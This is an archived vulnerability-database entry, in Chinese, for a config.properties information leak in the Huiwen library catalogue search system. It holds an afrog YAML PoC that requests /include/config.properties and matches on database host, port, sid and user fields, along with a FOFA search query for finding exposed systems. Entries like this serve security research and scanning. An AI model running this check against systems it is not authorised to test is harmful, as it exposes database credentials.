---
title: 'huiwen-book-config-properties-info-leak: 汇文 图书馆书目检索系统 config.properties 信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 汇文 图书馆书目检索系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huiwen-book-config-properties-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/LcdyG5lzEa-eKgIDskTIpJFL5oUZ3hDm80z98ssbLdtaojEH-e_hQrVvNPamNF0Gvt42olIsxCp6FHywPTixjF6rmD2gVx2bTalWwJQDc1cbqWWP2zGnngJ3f_Ct82PBkcXfGMpaGxbfY8K8KV1UmWIMw4HEFG28jz9YpA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B1%87%E6%96%87-%E5%9B%BE%E4%B9%A6%E9%A6%86%E4%B9%A6%E7%9B%AE%E6%A3%80%E7%B4%A2%E7%B3%BB%E7%BB%9F-config.properties-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B1%87%E6%96%87/%E6%B1%87%E6%96%87%20%E5%9B%BE%E4%B9%A6%E9%A6%86%E4%B9%A6%E7%9B%AE%E6%A3%80%E7%B4%A2%E7%B3%BB%E7%BB%9F%20config.properties%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/540
- https://github.com/zzzz966/HUIWEN
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0129597
- https://qkl.seebug.org/vuldb/ssvid-91135
- https://cve.imfht.com/poc_detail/161064d5a18292a6175cbba1c10db66baf8cf0a9
---

# huiwen-book-config-properties-info-leak: 汇文 图书馆书目检索系统 config.properties 信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LcdyG5lzEa-eKgIDskTIpJFL5oUZ3hDm80z98ssbLdtaojEH-e_hQrVvNPamNF0Gvt42olIsxCp6FHywPTixjF6rmD2gVx2bTalWwJQDc1cbqWWP2zGnngJ3f_Ct82PBkcXfGMpaGxbfY8K8KV1UmWIMw4HEFG28jz9YpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：汇文 图书馆书目检索系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

汇文 图书馆书目检索系统 /include/config.properties 文件中包含敏感信息，攻击者可以直接访问获取信息fofa: app="汇文软件-书目检索系统"

## PoC

```yaml
id: huiwen-book-config-properties-info-leak

info:
  name: 汇文 图书馆书目检索系统 config.properties 信息泄漏漏洞
  author: zan8in
  severity: high
  description: |-
    汇文 图书馆书目检索系统 /include/config.properties 文件中包含敏感信息，攻击者可以直接访问获取信息
    fofa: app="汇文软件-书目检索系统"
  tags: huiwen,book,config-properties,info-leak
  created: 2025/08/20

rules:
  r0:
    request:
      method: GET
      path: /include/config.properties
    expression: response.status == 200 && response.body.bcontains(b'host') && response.body.bcontains(b'port=') && response.body.bcontains(b'sid=') && response.body.bcontains(b'user=')
expression: r0()
```

独立文件：[`pocs/2025/2025_huiwen-book-config-properties-info-leak-汇文-图书馆书目检索系统-config-properties-信息泄漏漏洞.yaml`](../../pocs/2025/2025_huiwen-book-config-properties-info-leak-汇文-图书馆书目检索系统-config-properties-信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huiwen-book-config-properties-info-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B1%87%E6%96%87-%E5%9B%BE%E4%B9%A6%E9%A6%86%E4%B9%A6%E7%9B%AE%E6%A3%80%E7%B4%A2%E7%B3%BB%E7%BB%9F-config.properties-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B1%87%E6%96%87/%E6%B1%87%E6%96%87%20%E5%9B%BE%E4%B9%A6%E9%A6%86%E4%B9%A6%E7%9B%AE%E6%A3%80%E7%B4%A2%E7%B3%BB%E7%BB%9F%20config.properties%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/540
- https://github.com/zzzz966/HUIWEN
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0129597
- https://qkl.seebug.org/vuldb/ssvid-91135
- https://cve.imfht.com/poc_detail/161064d5a18292a6175cbba1c10db66baf8cf0a9
